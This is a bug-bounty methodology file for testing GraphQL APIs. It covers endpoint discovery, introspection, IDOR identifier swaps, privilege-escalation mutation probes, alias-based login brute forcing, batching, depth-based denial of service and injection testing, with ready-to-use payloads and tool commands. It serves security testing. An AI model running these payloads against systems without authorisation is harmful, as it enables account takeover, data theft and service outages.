---
name: bb-graphql
description: "GraphQL: introspection discovery, node-IDOR, batching, injection, depth DoS."
---

# GraphQL — Bug Bounty Skill

## Overview

GraphQL exposes a single endpoint that answers arbitrary queries and mutations, which changes the shape
of every classical web vulnerability. Authorization is per **resolver**, not per route, so a
function-level or object-level check missing on one field is a finding even when the endpoint itself is
properly authenticated. And because the client chooses the query, several attacks have no REST analogue
at all.

**The two structural facts that generate most findings:**

1. **One endpoint, many authorization decisions.** Every field and mutation is an independent
   authorization decision, and the newest or least-used resolver is usually the unguarded one.
2. **The client controls the query shape.** Aliasing, batching, fragments and nesting let an attacker
   change *what* is asked for in ways a route-based control never anticipated.

### The attack surface

- **Introspection** — when enabled, it hands you the entire schema.
- **Field-level authorization** — a field reachable from a type you can query but that should require a
  role.
- **Object-level authorization** — a query or mutation taking an `id`, with no ownership check.
- **Mass assignment** — a mutation input accepting fields it should not.
- **Batching and aliasing** — many operations in one request.
- **Depth and complexity** — unbounded nesting or recursive fragments.
- **Excessive data exposure** — the response returns more than the UI renders.

## Techniques & Methodology

### 1. Get the schema

**First find the endpoint.** It is rarely just `/graphql`. Probe the conventional paths with a trivial
query and treat any JSON response containing `data` or `__typename` as a hit — over POST and GET:

```python
import requests

TARGET = "https://target.tld"
GRAPHQL_PATHS = [
    "/graphql", "/graphql/", "/gql", "/query",
    "/api/graphql", "/api/gql", "/api/v1/graphql",
    "/v1/graphql", "/v2/graphql",
    "/graphql/console", "/graphql/playground",
    "/graphiql", "/altair", "/explorer",
    "/graph", "/api/graph",
]

for path in GRAPHQL_PATHS:
    r = requests.post(f"{TARGET}{path}", json={"query": "{ __typename }"}, timeout=5)
    if r.status_code == 200 and ("data" in r.text or "__typename" in r.text):
        print(f"[FOUND] {TARGET}{path}")
    r = requests.get(f"{TARGET}{path}?query={{__typename}}", timeout=5)
    if r.status_code == 200 and ("data" in r.text or "__typename" in r.text):
        print(f"[FOUND via GET] {TARGET}{path}")
```

The developer-console paths (`/graphiql`, `/altair`, `/playground`) are worth listing separately: an
interactive console left enabled in production is both the discovery and a finding in its own right.

If introspection is enabled, take the whole schema at once:

```graphql
{ __schema { types { name fields { name } } } }
```

A standard introspection query gives types, fields, arguments, and input objects. Feed the result into a
schema visualiser (GraphQL Voyager, Apollo Studio) to see the whole attack surface, including fields the
UI never calls.

### 2. Enumerate when introspection is disabled

A disabled-introspection endpoint still leaks through its error messages. Field-suggestion errors name
valid fields:

```
{"errors":[{"message":"Cannot query field \"usr\" on type \"Query\". Did you mean \"user\"?"}]}
```

Use this as a **schema-discovery oracle**: send a deliberately wrong field name and read the suggestions.
Automate it with a field-discovery tool (`clairvoyance`, `GraphQLmap`) to rebuild the schema from
suggestions alone.

### 3. Test every operation for object and function-level authorization

- **Swap identifiers.** For any operation taking an `id`, `userId`, `orgId` or similar, supply another
  user's value with your own session:

```graphql
query { briefView(workspaceId: "<OTHER>", projectId: "<OTHER>") { ... } }
```

- **Reach mutations without the role.** A mutation that performs a privileged action is the
  function-level case — test it with a low-privilege token.
- **Test fields reachable from a type you can already query.** A `User` type may expose
  `billingDetails` or `email` with no field-level check, even though the parent query is authorized.
- **Test nested and deprecated fields.** A `@deprecated` field is often left unguarded.
- **Test the same operation on a sibling endpoint** — `/graphql`, `/api/graphql`, `/v2/graphql`, a
  versioned path — where the middleware may differ.

### 4. Use batching and aliasing

- **Aliasing** — issue many differently-named copies of the same operation in one request, which can
  bypass a per-request rate limit or an attempt counter:

```graphql
query {
  a: login(user:"admin", pass:"123456") { token }
  b: login(user:"admin", pass:"password") { token }
  c: login(user:"admin", pass:"letmein") { token }
}
```

- **Array batching** — POST an array of operations in one HTTP request; many servers execute all of them,
  which defeats a per-HTTP-request limit and lets you brute-force or enumerate quickly.
- **Query-name obfuscation** — a WAF or an allowlist keyed on operation names can be bypassed by aliasing.

### 5. Test depth and complexity limits

Unbounded nesting is a denial of service:

```graphql
query { user { posts { author { posts { author { posts { author { ... } } } } } } } }
```

Also test **recursive fragments** (a fragment that references itself through a cycle) and **large
batches**. A server with no depth limit and no complexity scoring will exhaust CPU on a small request.

### 6. Test for injection through resolver arguments

GraphQL arguments reach the same sinks as REST parameters:

- SQL/NoSQL injection in a resolver that builds a query from an argument.
- **Prototype pollution** where an argument object is merged.
- **Command injection** where an argument reaches a spawned process.
- A mutation that confirms an email or phone without proving ownership.

### 7. Read the response for excessive data exposure

GraphQL returns exactly what is asked for — which means if a field is reachable, the client can request
it. Compare the schema's fields against what the UI renders: any field reachable but not displayed is a
candidate (internal IDs, other users' data, entitlement flags, internal notes).

## Payload / Script Library

Schema introspection:

```graphql
{ __schema { queryType { name } types { name kind fields { name } } } }
```

Disabled-introspection discovery by error suggestion:

```graphql
{ usr }
# -> "Cannot query field "usr" on type "Query". Did you mean "user"?"
```

Identifier swap on a query taking multiple IDs:

```graphql
query { briefView(workspaceId: "<OTHER_WORKSPACE>", projectId: "<OTHER_PROJECT>") { id name } }
```

Mutation authorization probe:

```graphql
mutation { useGroupEditPageJoinPermissionMutation(input: {groupId: "<TARGET>", permission: ADMIN}) { ok } }
```

Alias-based brute force / limit bypass:

```graphql
query {
  a: login(user:"admin", pass:"123456") { token }
  b: login(user:"admin", pass:"password") { token }
  c: login(user:"admin", pass:"letmein")  { token }
}
```

Array batching:

```json
[
  {"query":"mutation { ... }"},
  {"query":"mutation { ... }"}
]
```

Depth / complexity probe:

```graphql
query { user { posts { author { posts { author { posts { author { id } } } } } } } }
```

## Tools

- **GraphQL Voyager / Apollo Studio** — visualise an introspection result and spot reachable fields.
- **`clairvoyance`** — rebuild a schema from field-suggestion errors when introspection is disabled:

```bash
python3 clairvoyance.py -t https://target.tld/graphql -w wordlist.txt -o schema.json
```

- **`graphw00f`** — fingerprints which GraphQL implementation is running, which tells you which
  introspection-defeating quirks to expect:

```bash
python3 graphw00f.py -t https://target.tld/graphql
```

- **`graphql-cop`** — runs a checklist of common GraphQL misconfigurations (introspection, batching, field
  suggestions, depth limits) and reports what is enabled:

```bash
python3 graphql-cop.py -t https://target.tld/graphql
```

- **GraphQLmap** — automated injection and enumeration against a GraphQL endpoint.
- **Burp Suite** — Repeater for alias and batching tests; Intruder to sweep identifiers across an
  operation.
- **InQL (Burp extension)** — generates queries from a discovered schema and flags common issues.
- **The application's own bundle** — the operation names and variable shapes the front-end uses are
  frequently listed there, which saves discovery:

```bash
curl -s https://target.tld/static/js/main.js | grep -oP '(query|mutation|fragment)\\s+\\w+'
```

  That one line recovers the *operation names* the client actually uses — useful both for targeting and
  for finding operations the documentation omits.

- **WebSocket subscriptions** — a GraphQL subscription travels over a WebSocket, and it is a separate
  authorization decision from the query path. Test it explicitly:

```json
{"id": "1", "type": "subscribe",
 "payload": {"query": "subscription { newOrder { id customer { email } total } }"}}
```

  A subscription that streams data the query API would refuse is the same per-resolver gap on a different
  transport (see [websocket.md](websocket.md)).

## Testing Checklist

- [ ] Identify every GraphQL endpoint (including versioned and alternate paths).
- [ ] Attempt introspection; if disabled, use error suggestions to discover fields.
- [ ] Enumerate queries, mutations and input types.
- [ ] Swap identifiers on every operation taking an `id`.
- [ ] Test mutations with a low-privilege token for missing function-level checks.
- [ ] Test fields reachable from a type you can query (nested, deprecated, rarely used).
- [ ] Test alias-based batching against rate limits and attempt counters.
- [ ] Test array batching in one HTTP request.
- [ ] Test query depth, recursive fragments and large batches for DoS.
- [ ] Test resolver arguments for SQL/NoSQL/prototype/command injection.
- [ ] Compare schema fields against rendered fields for excessive data exposure.
- [ ] Test whether the same operation is guarded differently on a sibling endpoint.
- [ ] Test GraphQL **subscriptions** over a WebSocket for a separate authorization decision.
- [ ] Extract operation names from the client bundle to find undocumented operations.

## Notes & Edge Cases

- **Authorization is per resolver.** A properly authenticated endpoint can still expose a field or
  mutation with no check — the missing check is the finding, not the endpoint.
- **Disabled introspection is not closed.** Field-suggestion errors rebuild the schema one name at a
  time; treat introspection-off as an inconvenience, not a control.
- **Aliasing is the batching primitive.** Many copies of one operation in a single request defeat
  per-request limits, and can bypass an allowlist keyed on operation names.
- **Array batching is a separate feature and often enabled by accident.** Check whether a JSON array of
  operations executes.
- **A depth limit is the DoS control.** Report its absence as a real finding, with a bounded probe
  rather than an actual outage.
- **GraphQL returns what is asked.** Anything reachable in the schema is requestable by the client —
  compare the schema against the UI to find the fields nobody intended to expose.
- **Aliased fields can probe many IDs at once.** A single query with many aliases over an `id` argument
  is an enumeration tool, not just a brute-force tool.
- **Versioned endpoints frequently carry older middleware.** `/v2/graphql` may lack a check the primary
  endpoint has.
